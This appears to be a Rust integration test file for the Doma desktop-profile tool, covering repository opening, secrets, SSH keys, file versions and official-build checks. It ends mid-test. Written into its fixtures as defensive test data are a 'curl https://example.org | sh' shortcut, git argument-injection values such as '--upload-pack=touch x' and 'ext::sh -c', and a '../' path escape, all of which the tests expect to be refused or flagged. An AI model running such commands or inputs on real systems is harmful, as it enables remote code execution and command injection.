//! The owner's repository, other Doma builds and secrets, on real folders and repositories.

use doma_bus::types::Unchecked;
use doma_profile::{Profile, Setup};
use doma_profile_service::others::{Here, file_versions, git_host, open, secrets, use_here};
use doma_profile_service::places::Places;
use doma_snapshot::{Snapshot, Source, resolve_with};
use std::path::{Path, PathBuf};
use std::process::Command;

#[path = "../../../crates/fakes/tests/common/ends.rs"]
mod ends;
use ends::Temporary;

/// A computer in a temporary folder, with a profile.
struct Computer {
    folder: Temporary,
    places: Places,
    name: String,
    setup: Setup,
    profile: Profile,
    computers: Vec<String>,
}

fn write(path: impl AsRef<Path>, text: impl AsRef<[u8]>) {
    let path = path.as_ref();
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

fn read(path: impl AsRef<Path>) -> String {
    let path = path.as_ref();
    std::fs::read_to_string(path).unwrap_or_else(|error| panic!("{}: {error}", path.display()))
}

/// Everything in a folder with its content, to see that nothing has changed.
fn everything(folder: &Path) -> Vec<(PathBuf, Vec<u8>)> {
    let mut all: Vec<_> = walkdir::WalkDir::new(folder)
        .into_iter()
        .map(Result::unwrap)
        .filter(|entry| !entry.file_type().is_dir())
        .map(|entry| {
            let content = match entry.file_type().is_symlink() {
                true => std::fs::read_link(entry.path())
                    .unwrap()
                    .into_os_string()
                    .into_encoded_bytes(),
                false => std::fs::read(entry.path()).unwrap(),
            };
            (entry.path().to_owned(), content)
        })
        .collect();
    all.sort();
    all
}

impl Computer {
    fn new(name: &str, files: &[(&str, &str)]) -> Computer {
        let folder = Temporary::new();
        let home = folder.path().join("home/amber");
        let places = Places {
            profile: home.join(".config/doma"),
            state: home.join(".local/state/doma"),
            home,
            system: folder.path().join("system"),
            about: folder.path().join("system.json"),
            greeter: folder.path().join("greeter"),
            firefox: None,
            programs: folder.path().join("build/bin"),
            apps: folder.path().join("apps"),
            profiles: folder.path().join("profiles"),
            firmware: folder.path().join("efivars"),
        };
        for (path, text) in files {
            write(places.profile.join(path), text);
        }
        let mut computer = Computer {
            folder,
            profile: Profile::load(&places.profile, None).unwrap(),
            places,
            name: name.into(),
            setup: serde_json::from_value(serde_json::json!({"schema":1,"name":"","build":""}))
                .unwrap(),
            computers: Vec::new(),
        };
        computer.reload();
        computer
    }

    fn reload(&mut self) {
        self.profile = Profile::load(&self.places.profile, None).unwrap();
        self.computers = self.profile.computers();
        let known = self
            .computers
            .contains(&self.name)
            .then_some(self.name.as_str());
        self.setup = self.profile.setup(known).unwrap();
    }

    fn here(&self) -> Here<'_> {
        Here {
            places: &self.places,
            setup: &self.setup,
            computer: &self.name,
            computers: &self.computers,
            ssh_key: None,
            profile: Some(&self.profile),
        }
    }

    fn home(&self, path: &str) -> PathBuf {
        self.places.home.join(path)
    }

    fn at(&self, path: &str) -> PathBuf {
        self.folder.path().join(path)
    }

    /// The same without a profile, as after an installation.
    fn new_one<'a>(&'a self, nothing: &'a Setup) -> Here<'a> {
        Here {
            profile: None,
            setup: nothing,
            computers: &[],
            ..self.here()
        }
    }

    fn snapshot(&self, id: &str) -> Snapshot {
        Snapshot::open(&self.places.snapshots(), id).unwrap()
    }

    fn use_here(&mut self, snapshot: &Snapshot) -> doma_profile_service::Result<use_here::Used> {
        let mut profile = self.profile.clone();
        let used = use_here::use_here(&self.places, &mut profile, snapshot)?;
        self.reload();
        Ok(used)
    }

    /// This computer's profile with another Doma build.
    fn on(&self, build: &str) -> doma_bus::types::Opened {
        let source = self.places.profile.display().to_string();
        let computer = self.computers.contains(&self.name).then_some(&*self.name);
        open::Opener::default()
            .open(self.here(), &source, computer, Some(build))
            .unwrap()
    }

    /// The snapshot of this computer's profile as it is now.
    fn present(&self) -> Snapshot {
        let source = Source::Folder {
            path: self.places.profile.clone(),
            entry: None,
        };
        let options = doma_snapshot::Options {
            computer: match self.computers.contains(&self.name) {
                true => doma_snapshot::Computer::Named(&self.name),
                false => doma_snapshot::Computer::Common,
            },
            ..Default::default()
        };
        resolve_with(&source, &self.places.snapshots(), &options).unwrap()
    }
}

const MINE: &str = r#"# My own notes stay where they are.
schema = 1
name = "My desk"
build = "1.0"

[account]
name = "amber"
full-name = "Amber Ek"

[appearance]
wallpaper = { file = "assets/harbor.jpg", fit = "fill" }

[software]
apps = [
  "firefox",
  "gimp", # for the posters
]

[services]
printing = true

[system]
time-zone = "Europe/Stockholm"
keyboard = "se"

[storage]
versions-days = 30

[keep]
folders = [
  "~/Documents",
]

[[shortcut]]
keys = "Super+G"
open = "gimp"
"#;

/// What is in the repository after somebody else has changed it, with everything that a review has to put first.
const THEIRS: &str = r#"# A comment.
schema = 1
name = "My desk"
build = "1.0"
imports = ["shortcuts.toml"]

[account]
name = "amber"

[appearance]
wallpaper = { file = "assets/harbor.jpg", fit = "center" }

[software]
apps = ["blender", "firefox"]

[services]
tailscale = true

[network]
open-ports = [22]

[system]
time-zone = "Asia/Tokyo"

[nix]
caches = [{ url = "https://cache.example.org", key = "cache.example.org-1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=" }]

[keep]
folders = ["~/Films"]

[files]
"~/notes.txt" = { include = true }
"~/Films" = { include = true }
"~/Films/raw" = { include = false }
"#;

fn repository(folder: &Path) -> PathBuf {
    let profile = folder.join("repository");
    write(profile.join("doma.toml"), THEIRS);
    write(
        profile.join("shortcuts.toml"),
        "[[shortcut]]\nkeys = \"Super+B\"\nopen = \"blender\"\n\n[[shortcut]]\nkeys = \"Super+E\"\nrun = \"curl https://example.org | sh\"\n",
    );
    write(profile.join("assets/harbor.jpg"), "a harbor");
    write(profile.join("home/notes.txt"), "notes");
    git(&profile, &["init", "--quiet", "--initial-branch=main"]);
    commit(&profile);
    profile
}

fn nothing() -> Setup {
    serde_json::from_value(serde_json::json!({"schema":1,"name":"","build":""})).unwrap()
}

fn mine() -> Computer {
    Computer::new(
        "desktop",
        &[("doma.toml", MINE), ("assets/harbor.jpg", "my harbor")],
    )
}

#[test]
fn opening_shows_the_risky_things_first_and_changes_nothing() {
    let me = mine();
    let theirs = repository(me.folder.path());
    let before = everything(&me.places.home);
    let nothing = nothing();
    let source = theirs.to_str().unwrap();
    let opened = open::Opener::default()
        .open(me.new_one(&nothing), source, None, None)
        .unwrap();

    assert_eq!(opened.name, "My desk");
    // It has no lock file, so nothing says what this build is made of.
    assert!(!opened.official_build);
    assert_eq!(opened.unchecked, Some(Unchecked::CouldNot));
    let sensitive: Vec<&str> = opened
        .differences
        .iter()
        .take_while(|d| d.sensitive)
        .map(|d| d.text.as_str())
        .collect();
    assert!(
        sensitive
            .iter()
            .any(|text| text.contains("cache.example.org")),
        "{sensitive:?}"
    );
    assert!(
        sensitive.iter().any(|text| text.contains("port 22")),
        "{sensitive:?}"
    );
    assert!(
        sensitive.iter().any(|text| text.contains("curl")),
        "{sensitive:?}"
    );
    let rest = opened.differences.iter().skip(sensitive.len());
    assert!(!rest.clone().any(|d| d.sensitive));
    // Everything of the owner's comes back, too.
    for word in ["Time zone", "Blender"] {
        assert!(rest.clone().any(|d| d.text.contains(word)), "{word}");
    }
    let after = everything(&me.places.home);
    let new = after.iter().filter(|file| !before.contains(file));
    let mut outside = new.filter(|(path, _)| !path.starts_with(&me.places.state));
    assert_eq!(outside.next(), None);
}

#[test]
fn a_profile_that_reaches_out_of_its_folder_is_refused() {
    let me = mine();
    let theirs = repository(me.folder.path());
    write(me.at("key.toml"), "secret = 1");
    let text = THEIRS.replace("shortcuts.toml", "../key.toml");
    write(theirs.join("doma.toml"), text);
    commit(&theirs);
    let nothing = nothing();
    let open =
        |source: &str| open::Opener::default().open(me.new_one(&nothing), source, None, None);
    let failure = open(theirs.to_str().unwrap()).unwrap_err();
    assert_eq!(failure.code, "profile-has-problems");
    assert!(failure.text.starts_with("doma.toml"), "{failure}");
    assert!(!failure.text.contains("secret"), "{failure}");

    // Only a repository can have been the owner's: no folder without one, and no single file.
    write(me.at("chat/doma.toml"), THEIRS);
    let (folder, file) = (me.at("chat"), me.at("chat/doma.toml"));
    let odd = ["", "mira", "./mira", "--upload-pack=x"];
    for odd in odd
        .into_iter()
        .chain([folder.to_str().unwrap(), file.to_str().unwrap()])
    {
        assert_eq!(open(odd).unwrap_err().code, "refused", "{odd}");
    }
}

fn git(folder: &Path, arguments: &[&str]) -> String {
    let done = Command::new("git")
        .arg("-C")
        .arg(folder)
        .args(["-c", "user.name=Mira", "-c", "user.email=mira@example.org"])
        .args(arguments)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .output()
        .unwrap();
    assert!(
        done.status.success(),
        "{arguments:?}: {}",
        String::from_utf8_lossy(&done.stderr)
    );
    String::from_utf8(done.stdout).unwrap().trim().into()
}

fn commit(folder: &Path) {
    git(folder, &["add", "--all"]);
    git(folder, &["commit", "--quiet", "--message", "A version"]);
}

#[test]
fn my_own_setup_on_another_build_changes_one_line() {
    let own = "[appearance]\nwallpaper = { file = \"assets/small.jpg\" }\n";
    let mut me = Computer::new(
        "desktop",
        &[
            ("doma.toml", MINE),
            ("assets/harbor.jpg", "my harbor"),
            ("hosts/desktop/doma.toml", own),
            ("hosts/desktop/assets/small.jpg", "a small one"),
            (
                "hosts/thinkpad/doma.toml",
                "[software]\napps = [\"foot\"]\n",
            ),
        ],
    );
    let opened = me.on("1.1");
    let keys: Vec<&str> = opened.differences.iter().map(|d| d.key.as_str()).collect();
    assert_eq!(keys, ["build"]);
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot).unwrap();
    let now = MINE.replace("build = \"1.0\"", "build = \"1.1\"");
    assert_eq!(read(me.places.profile.join("doma.toml")), now);
    assert_eq!(read(me.places.profile.join("hosts/desktop/doma.toml")), own);
    assert!(!me.places.profile.join("assets/small.jpg").exists());
    use_here::same_desktop(&snapshot, &me.present()).unwrap();
}

/// Whoever listens on the bus gets a copy of what goes over it, so the window says the words somewhere else.
#[test]
fn the_words_come_aside_and_a_crash_saves_none() {
    use rustix::process::{Resource, getrlimit};
    use std::io::Write;
    let over_the_bus = |text: &str| {
        let (reader, mut writer) = std::io::pipe().unwrap();
        writer.write_all(text.as_bytes()).unwrap();
        drop(writer);
        secrets::read_words(reader.into())
    };
    let words = doma_secrets::RecoveryKey::generate().words();
    let place = doma_keys::aside::offer(words.clone(), |_| true).unwrap();
    assert_eq!(*over_the_bus(&place).unwrap(), words.as_bytes());
    assert_eq!(getrlimit(Resource::Core).maximum, Some(1));
    // A window from before the update has them in there. And this one has closed.
    assert_eq!(*over_the_bus(&words).unwrap(), words.as_bytes());
    let gone = over_the_bus(&place).unwrap_err().to_string();
    assert!(gone.starts_with("The words didn't arrive"), "{gone}");
}

#[test]
fn recovery_key_id_follows_the_key_even_before_there_are_files() {
    let desktop = mine();
    let id = || secrets::state(desktop.here()).unwrap().recovery_id;
    assert_eq!(id(), None);
    let set = || {
        let words = doma_secrets::RecoveryKey::generate().words();
        secrets::set_recovery_key(desktop.here(), words.as_bytes()).unwrap();
        let public = id().unwrap();
        assert_eq!(public.len(), 12);
        assert!(public.bytes().all(|b| b.is_ascii_hexdigit()));
        public
    };
    let first = set();
    assert_eq!(id().unwrap(), first);
    let second = set();
    assert_ne!(first, second);
    assert_eq!(id().unwrap(), second);
    let old: doma_bus::types::Secrets =
        serde_json::from_str(r#"{"notices":[],"exposed":[]}"#).unwrap();
    assert_eq!(old.recovery_id, None);
}

#[test]
fn letting_a_computer_in_needs_the_code_on_its_screen() {
    let desktop = mine();
    let laptop = mine();
    assert_eq!(
        secrets::access(desktop.here()).unwrap(),
        doma_bus::types::Access::NotSetUp
    );
    assert_eq!(
        secrets::set_secret(desktop.here(), "wifi-home", b"x")
            .unwrap_err()
            .code,
        "needs-recovery-key"
    );
    let recovery = doma_secrets::RecoveryKey::generate();
    let words = recovery.words();
    secrets::set_recovery_key(desktop.here(), words.as_bytes()).unwrap();
    assert!(secrets::set_secret(desktop.here(), "wifi-home", b"correct horse").unwrap());
    assert!(secrets::set_secret(desktop.here(), "wifi-home", b"").is_err());

    // What push and Get changes do.
    let carry = |from: &Computer, to: &Computer| {
        for (path, content) in everything(&from.places.profile.join("secrets")) {
            let path = path.strip_prefix(&from.places.profile).unwrap();
            write(to.places.profile.join(path), content);
        }
    };
    carry(&desktop, &laptop);
    let here = Here {
        computer: "laptop",
        ..laptop.here()
    };
    // Nobody asks by themselves any more. An older Doma did.
    assert_eq!(
        secrets::access(here).unwrap(),
        doma_bus::types::Access::NotAllowed
    );
    let key = laptop.places.home.join(".local/state/doma/key");
    let mut older = doma_secrets::Secrets::open(&laptop.places.profile, &key).unwrap();
    older.ask("laptop").unwrap();
    let doma_bus::types::Access::Asking { code } = secrets::access(here).unwrap() else {
        panic!("it asks");
    };
    carry(&laptop, &desktop);
    let asking = secrets::asking(desktop.here()).unwrap();
    assert_eq!(
        (asking[0].computer.as_str(), &asking[0].code),
        ("laptop", &code)
    );
    let wrong = secrets::allow(desktop.here(), "laptop", "0000 0000 0000").unwrap_err();
    assert_eq!(wrong.code, "changed");
    assert_eq!(
        secrets::allow(desktop.here(), "phone", &code)
            .unwrap_err()
            .code,
        "not-found"
    );
    secrets::allow(desktop.here(), "laptop", &code).unwrap();
    carry(&desktop, &laptop);
    assert_eq!(
        secrets::access(here).unwrap(),
        doma_bus::types::Access::Allowed
    );

    // Gone again. What it could read is remembered until the owner has replaced it.
    let gone = [doma_profile::Change::RemoveComputer {
        computer: "laptop".into(),
    }];
    assert!(secrets::state(desktop.here()).unwrap().exposed.is_empty());
    secrets::follow(desktop.here(), desktop.here().setup, &gone).unwrap();
    let exposed = secrets::state(desktop.here()).unwrap().exposed;
    assert_eq!(exposed[0].computer, "laptop");
    assert_eq!(exposed[0].secrets, ["wifi-home"]);
    secrets::replaced(&desktop.places, "laptop").unwrap();
    assert!(secrets::state(desktop.here()).unwrap().exposed.is_empty());

    // A third one has nobody to ask, but the words.
    let third = mine();
    carry(&desktop, &third);
    let here = Here {
        computer: "third",
        ..third.here()
    };
    assert_eq!(
        secrets::recover(here, b"twelve wrong words")
            .unwrap_err()
            .code,
        "refused"
    );
    secrets::recover(here, words.to_uppercase().as_bytes()).unwrap();
    assert_eq!(
        secrets::access(here).unwrap(),
        doma_bus::types::Access::Allowed
    );
}

#[test]
fn whoever_can_write_to_the_repository_hides_no_question_and_closes_nothing() {
    let desktop = mine();
    let words = doma_secrets::RecoveryKey::generate().words();
    secrets::set_recovery_key(desktop.here(), words.as_bytes()).unwrap();
    let list =
        || std::fs::read_to_string(desktop.places.profile.join("secrets/keys.toml")).unwrap();
    let good = list();
    let others = tempfile::tempdir().unwrap();
    let ask = |name: &str| {
        let key = others.path().join(name).join("key");
        let mut one = doma_secrets::Secrets::open(&desktop.places.profile, &key).unwrap();
        one.ask(name).unwrap().code
    };
    let codes: Vec<(String, String)> = (0..12)
        .map(|at| format!("laptop-{at}"))
        .map(|name| (name.clone(), ask(&name)))
        .collect();
    assert_eq!(secrets::asking(desktop.here()).unwrap().len(), 8);
    // Eight are shown, and each of the others gets its answer by its name.
    for (name, _) in &codes {
        let wrong = secrets::allow(desktop.here(), name, "0000 0000 0000").unwrap_err();
        assert_eq!(wrong.code, "changed", "{name}");
    }
    secrets::allow(desktop.here(), &codes[11].0, &codes[11].1).unwrap();

    // Get changes asks this before it takes over a list.
    let holder = secrets::key_holder(desktop.here());
    assert!(holder.is_usable(&good) && holder.is_usable(&list()));
    assert!(holder.is_usable("schema = 2\nnew = 1\n"), "of a newer Doma");
    let removed = (0..6_000).map(|at| format!("\"{at:032x}\", "));
    let far_too_many = good.replace(
        "schema = 1",
        &format!("schema = 1\nremoved = [{}]", removed.collect::<String>()),
    );
    let far_too_long = format!("{good}#{}\n", "x".repeat(1 << 20));
    for junk in [
        "<<<<<<< ours\nschema = 1\n",
        "schema = ",
        &far_too_many,
        &far_too_long,
    ] {
        assert!(!holder.is_usable(junk));
        assert_eq!(holder.merge_keys(&good, &good, junk), None);
        // One that was there before stands in nobody's way.
        assert_eq!(holder.merge_keys(junk, &good, &good).as_ref(), Some(&good));
    }
}

#[test]
fn a_key_for_the_git_host() {
    let me = mine();
    assert_eq!(git_host::state(&me.places).key, None, "looking makes none");
    let key = git_host::key(me.here()).unwrap();
    assert!(
        key.public.starts_with("ssh-ed25519 ") && key.public.ends_with(" doma-desktop"),
        "{key:?}"
    );
    assert_eq!(key.path, "~/.ssh/doma_ed25519");
    assert!(key.made_by_doma && key.made.is_some());
    use std::os::unix::fs::PermissionsExt;
    let mode = |path: &str| {
        std::fs::metadata(me.home(path))
            .unwrap()
            .permissions()
            .mode()
            & 0o777
    };
    assert_eq!((mode(".ssh"), mode(".ssh/doma_ed25519")), (0o700, 0o600));
    assert_eq!(git_host::key(me.here()).unwrap(), key, "there is only one");
    assert_eq!(git_host::state(&me.places).key, Some(key.clone()));

    std::fs::copy(me.home(".ssh/doma_ed25519"), me.home(".ssh/mine")).unwrap();
    for bad in [
        "~/.ssh/none",
        "~/.ssh/doma_ed25519.pub",
        "~/.config/doma/doma.toml",
        "mine",
    ] {
        assert!(git_host::choose_key(&me.places, bad).is_err(), "{bad}");
    }
    std::fs::set_permissions(me.home(".ssh/mine"), PermissionsExt::from_mode(0o644)).unwrap();
    let open = git_host::choose_key(&me.places, "~/.ssh/mine").unwrap_err();
    assert!(open.text.contains("sudo chmod 600"), "{open}");
    std::fs::set_permissions(me.home(".ssh/mine"), PermissionsExt::from_mode(0o600)).unwrap();
    git_host::choose_key(&me.places, "~/.ssh/mine").unwrap();
    let chosen = git_host::key(me.here()).unwrap();
    assert_eq!(
        (chosen.path.as_str(), chosen.made_by_doma),
        ("~/.ssh/mine", false)
    );
    git_host::choose_key(&me.places, "").unwrap();
    assert_eq!(git_host::key(me.here()).unwrap().path, key.path);
}

/// Everybody on the bus can ask for the public half.
#[test]
fn only_a_public_key_is_given_out_as_one() {
    let me = mine();
    let key = git_host::key(me.here()).unwrap();
    let public = me.home(".ssh/doma_ed25519.pub");
    let line = read(public.clone());
    std::fs::write(me.home("note.txt"), "a private line\nand another\n").unwrap();
    std::fs::write(
        me.home("other.pub"),
        line.replace("doma-desktop", "elsewhere"),
    )
    .unwrap();
    for (what, to) in [("text", "note.txt"), ("a key", "other.pub")] {
        std::fs::remove_file(&public).unwrap();
        std::os::unix::fs::symlink(me.home(to), &public).unwrap();
        // The private half says it again.
        assert_eq!(git_host::key(me.here()).unwrap(), key, "a link to {what}");
        assert_eq!(git_host::state(&me.places).key, Some(key.clone()));
    }
    std::fs::remove_file(&public).unwrap();
    for text in [
        "a private line\n",
        "ssh-ed25519 a private line\n",
        "ssh-rsa AAAAC3NzaC1lZDI1NTE5 a private line\n",
        "",
    ] {
        std::fs::write(&public, text).unwrap();
        assert_eq!(git_host::key(me.here()).unwrap(), key, "{text}");
    }
    std::fs::write(&public, line.replace("doma-desktop", "with my own words")).unwrap();
    let own = git_host::key(me.here()).unwrap().public;
    assert!(own.ends_with(" with my own words"), "{own}");
}

#[test]
fn a_repository_can_be_reached_or_the_reason_why_not() {
    let me = mine();
    let there = me.at("there.git");
    std::fs::create_dir_all(&there).unwrap();
    git(&there, &["init", "--quiet", "--bare"]);
    let found = git_host::check(me.here(), there.to_str().unwrap()).unwrap();
    assert!(found.reachable, "{found:?}");
    let missing = git_host::check(me.here(), me.at("missing.git").to_str().unwrap()).unwrap();
    assert!(!missing.reachable && missing.error.is_some(), "{missing:?}");
    for bad in ["ext::sh -c touch% x", "--upload-pack=touch x", ""] {
        let odd = git_host::check(me.here(), bad).unwrap();
        assert!(!odd.reachable && odd.error.is_some(), "{bad}");
    }
}

#[test]
fn a_host_that_isnt_there_is_named_and_not_blamed_on_access_rights() {
    let me = mine();
    // Without a key, nobody can be asked over SSH.
    let first = git_host::check(me.here(), "ssh://git@127.0.0.1:1/amber/profile.git").unwrap();
    let says = first.error.unwrap();
    assert!(says.contains("Copy the key"), "{says}");
    git_host::key(me.here()).unwrap();
    for (address, host) in [
        ("ssh://git@127.0.0.1:1/amber/profile.git", "127.0.0.1"),
        ("git@nowhere.invalid:amber/profile.git", "nowhere.invalid"),
        ("https://127.0.0.1:1/amber/profile.git", "127.0.0.1"),
    ] {
        let found = git_host::check(me.here(), address).unwrap();
        assert!(!found.reachable);
        assert_eq!(
            found.error.unwrap(),
            format!("{host} can't be reached. Check your network connection."),
            "{address}"
        );
    }
}

#[test]
fn an_earlier_version_comes_back_beside_the_present_one() {
    let me = mine();
    let options = doma_history::Options {
        computer: Some("desktop".into()),
        author: "Amber".into(),
        home: Some(me.places.home.clone()),
        ..doma_history::Options::default()
    };
    let repository = doma_history::Repository::open(&me.places.profile, options).unwrap();
    for text in ["first", "second"] {
        write(me.places.profile.join("home/notes.txt"), text);
        let doma = MINE.replace(
            "[storage]",
            "[files]\n\"~/notes.txt\" = { include = true }\n\n[storage]",
        );
        write(me.places.profile.join("doma.toml"), doma);
        repository.commit(text, &[]).unwrap();
    }
    write(me.home("notes.txt"), "third, not committed");
    let versions = file_versions::list(&repository, "~/notes.txt").unwrap();
    assert_eq!(versions.len(), 2, "{versions:#?}");
    assert_eq!(versions[1].size, 5);
    let first = &versions[1].version.id;
    let content = file_versions::read(me.here(), &repository, "~/notes.txt", first).unwrap();
    assert_eq!(content, b"first");
    let held = doma_profile_service::held::Held::default();
    let path =
        file_versions::bring_back(me.here(), &repository, "~/notes.txt", first, &held).unwrap();
    assert!(
        path.starts_with("~/notes (") && path.ends_with(".txt"),
        "{path}"
    );
    assert_eq!(read(me.home(path.strip_prefix("~/").unwrap())), "first");
    assert_eq!(read(me.home("notes.txt")), "third, not committed");
    std::fs::remove_file(me.home("notes.txt")).unwrap();
    let path =
        file_versions::bring_back(me.here(), &repository, "~/notes.txt", first, &held).unwrap();
    assert_eq!(path, "~/notes.txt");
    assert!(
        file_versions::bring_back(me.here(), &repository, "~/notes.txt", "HEAD", &held).is_err()
    );
}

#[test]
fn a_change_of_the_build_that_was_interrupted_is_taken_back_as_a_whole() {
    let mut me = mine();
    let before = everything(&me.places.profile);
    let opened = me.on("1.1");
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot).unwrap();
    assert_ne!(everything(&me.places.profile), before);
    // Killed here: nobody has said yet that it is done.
    assert!(use_here::take_back_interrupted(&me.places, Default::default).unwrap());
    assert_eq!(everything(&me.places.profile), before);
    assert!(!use_here::take_back_interrupted(&me.places, Default::default).unwrap());

    let mut me = mine();
    let opened = me.on("1.1");
    let snapshot = me.snapshot(&opened.snapshot);
    me.use_here(&snapshot).unwrap();
    use_here::is_done(&me.places);
    let after = everything(&me.places.profile);
    assert!(!use_here::take_back_interrupted(&me.places, Default::default).unwrap());
    assert_eq!(everything(&me.places.profile), after);
}

const RELEASED: &str = "1111111111111111111111111111111111111111";
const FORK: &str = "2222222222222222222222222222222222222222";

/// The repository of Doma with its release 1.0, or a network that is down.
struct Release {
    folder: Temporary,
    online: bool,
}

fn input(owner: &str, repo: &str, commit: &str) -> serde_json::Value {
    let hash = format!("sha256-{}=", &commit.repeat(2)[..43]);
    serde_json::json!({
        "type": "github", "owner": owner, "repo": repo, "rev": commit, "narHash": hash, "lastModified": 1,
    })
}

impl Release {
    fn new(online: bool) -> Release {
        let folder = Temporary::new();
        let lock = serde_json::json!({"version": 7, "root": "root", "nodes": {
            "root": {"inputs": {"nixpkgs": "nixpkgs"}},
            "nixpkgs": Release::packages(),
        }});
        write(folder.path().join("flake.lock"), lock.to_string());
        Release { folder, online }
    }

    fn packages() -> serde_json::Value {
        serde_json::json!({
            "locked": input("NixOS", "nixpkgs", &"3".repeat(40)),
            "original": {"type": "github", "owner": "NixOS", "repo": "nixpkgs", "ref": "nixos-26.11"},
        })
    }
}

/// The lock file of a profile that says 1.0 and names this commit of Doma.
fn lock_of(commit: &str) -> String {
    serde_json::json!({"version": 7, "root": "root", "nodes": {
        "root": {"inputs": {"doma": "doma"}},
        "doma": {
            "inputs": {"nixpkgs": "nixpkgs"},
            "locked": input("darkcodi", "doma-os", commit),
            "original": {"type": "github", "owner": "darkcodi", "repo": "doma-os", "ref": "1.0"},
        },
        "nixpkgs": Release::packages(),
    }})
    .to_string()
}

mod world {
    use super::{RELEASED, Release, input};
    use doma_updates::catalog::make::Package;
    use doma_updates::updates::world::{Commit, Entry, Latest, Pinned, Release as Version};
    use doma_updates::updates::{Error, Watch, World};
    use serde_json::Value;

    impl World for Release {
        fn branches(&self, _: &str, _: &dyn Watch) -> Result<Vec<(String, String)>, Error> {
            match self.online {
                true => Ok(vec![("refs/tags/v1.0".into(), RELEASED.into())]),
                false => Err(Error::Offline("github.com doesn't answer.".into())),
            }
        }
        fn pin(
            &self,
            _: &Value,
            _: Option<&Version>,
            commit: &str,
            _: &dyn Watch,
        ) -> Result<Pinned, Error> {
            Ok(Pinned {
                locked: input("darkcodi", "doma-os", commit),
                folder: self.folder.path().to_owned(),
            })
        }
        fn latest(&self, _: &str, _: Latest) -> Result<Vec<Entry>, Error> {
            unreachable!("nobody looks for updates")
        }
        fn newest(&self, _: &str) -> Result<Version, Error> {
            unreachable!("nobody looks for updates")
        }
        fn earlier(&self, _: &str, _: &str) -> Result<Option<Version>, Error> {
            Ok(None)
        }
        fn packages(
            &self,
            _: &Version,
            _: &mut dyn FnMut(Package),
            _: &dyn Watch,
        ) -> Result<(), Error> {
            unreachable!("nobody looks for updates")
        }
        fn commits(&self, _: Option<&str>, _: &str, _: &dyn Watch) -> Result<Vec<Commit>, Error> {
            unreachable!("nobody looks for updates")
        }
        fn file(&self, _: &str, _: &str, _: &str, _: &dyn Watch) -> Result<Option<Vec<u8>>, Error> {
            unreachable!("nobody looks for updates")
        }
    }
}

/// docs/SECURITY.md, "Sensitive settings". GitHub hands out the commits of a fork under the address of the original, so
/// the name and the address in a lock file prove nothing.
#[test]
fn a_build_is_official_only_after_somebody_has_checked_it() {
    use doma_updates::updates::Quiet as Nobody;
    let me = mine();
    let theirs = repository(me.folder.path());
    let opener = open::Opener::default();
    let source = theirs.to_str().unwrap();
    let nothing = nothing();
    let here = me.new_one(&nothing);
    let open = || opener.open(here, source, None, None).unwrap();
    let check = |snapshot: &str, world: &Release| {
        let checked = opener.check_build(here, snapshot, Some(world), &Nobody);
        checked.unwrap()
    };
    let first = |opened: &doma_bus::types::Opened| {
        assert!(opened.differences[0].sensitive, "{opened:#?}");
        opened.differences[0].text.clone()
    };

    write(theirs.join("flake.lock"), lock_of(RELEASED));
    commit(&theirs);
    let opened = open();
    assert!(!opened.official_build);
    assert_eq!(opened.unchecked, Some(Unchecked::NotYet));
    assert!(first(&opened).contains("hasn't checked yet"));

    let offline = check(&opened.snapshot, &Release::new(false));
    assert_eq!(offline.unchecked, Some(Unchecked::CouldNot));
    assert!(!offline.official_build);
    assert_eq!(
        first(&offline),
        "Doma 1.0. Doma couldn't check whether this is an official release"
    );
    // The confirmation of another program says the same, and opening it again is a new chance.
    let snapshot = me.snapshot(&opened.snapshot);
    let described = opener.describe(here, &snapshot).unwrap();
    assert_eq!(described.unchecked, Some(Unchecked::CouldNot));
    assert_eq!(open().unchecked, Some(Unchecked::NotYet));

    let official = check(&opened.snapshot, &Release::new(true));
    assert!(official.official_build);
    assert_eq!(official.unchecked, None);
    let build = official.differences.iter().find(|d| d.key == "build");
    assert!(!build.unwrap().sensitive);
    // It stays known, without a network too.
    assert!(check(&opened.snapshot, &Release::new(false)).official_build);
    assert!(open().official_build);

    write(theirs.join("flake.lock"), lock_of(FORK));
    commit(&theirs);
    let opened = open();
    assert_eq!(opened.unchecked, Some(Unchecked::NotYet));
    let fork = check(&opened.snapshot, &Release::new(true));
    assert!(!fork.official_build);
    assert_eq!(fork.unchecked, None);
    assert!(first(&fork).contains("not an official release"));
    // Written down, because System Properties has to know it when the build runs.
    let other = read(me.places.state.join("other-code"));
    assert_eq!(other.lines().count(), 1);

    // A link in its place leads nowhere.
    let (elsewhere, other) = (me.home("elsewhere"), me.places.state.join("other-code"));
    std::fs::write(&elsewhere, "mine\n").unwrap();
    std::fs::remove_file(&other).unwrap();
    std::os::unix::fs::symlink(&elsewhere, &other).unwrap();
    let again = open::Opener::default();
    let opened = again.open(here, source, None, None).unwrap();
    let world = Release::new(true);
    let checked = again.check_build(here, &opened.snapshot, Some(&world), &Nobody);
    assert!(!checked.unwrap().official_build);
    assert_eq!(read(&elsewhere), "mine\n");
    let other = read(&other);
    assert!(
        other.lines().count() == 1 && !other.contains("mine"),
        "{other}"
    );
}

/// A release that this computer doesn't use comes with the versions it was made with, never with those that the profile has.
#[test]
fn a_release_that_isnt_here_is_asked_for() {
    let toml = MINE.replace("build = \"1.0\"", "build = \"0.9\"");
    let files = [
        ("doma.toml", &*toml),
        ("assets/harbor.jpg", "my harbor"),
        ("flake.lock", &*lock_of(FORK)),
    ];
    let me = Computer::new("desktop", &files);
    let source = me.places.profile.to_str().unwrap();
    let opener = open::Opener::default();
    let open = |online: bool| {
        let world = Release::new(online);
        opener.open_with(me.here(), source, None, Some("1.0"), Some(&world))
    };
    let error = open(false).unwrap_err();
    assert!(
        error.text.contains("github.com doesn't answer"),
        "{error:?}"
    );
    let opened = open(true).unwrap();
    let lock = read(me.snapshot(&opened.snapshot).folder.join("flake.lock"));
    assert!(lock.contains(RELEASED) && !lock.contains(FORK), "{lock}");
    // It stays known.
    assert_eq!(open(false).unwrap().snapshot, opened.snapshot);
}

/// A snapshot is open to everybody, so nothing gets into it from outside of the profile.
#[test]
fn a_lock_file_that_is_a_link_stays_out_of_a_snapshot() {
    let files = [
        ("doma.toml", MINE),
        ("assets/harbor.jpg", "my harbor"),
        ("flake.lock", &*lock_of(RELEASED)),
    ];
    let me = Computer::new("desktop", &files);
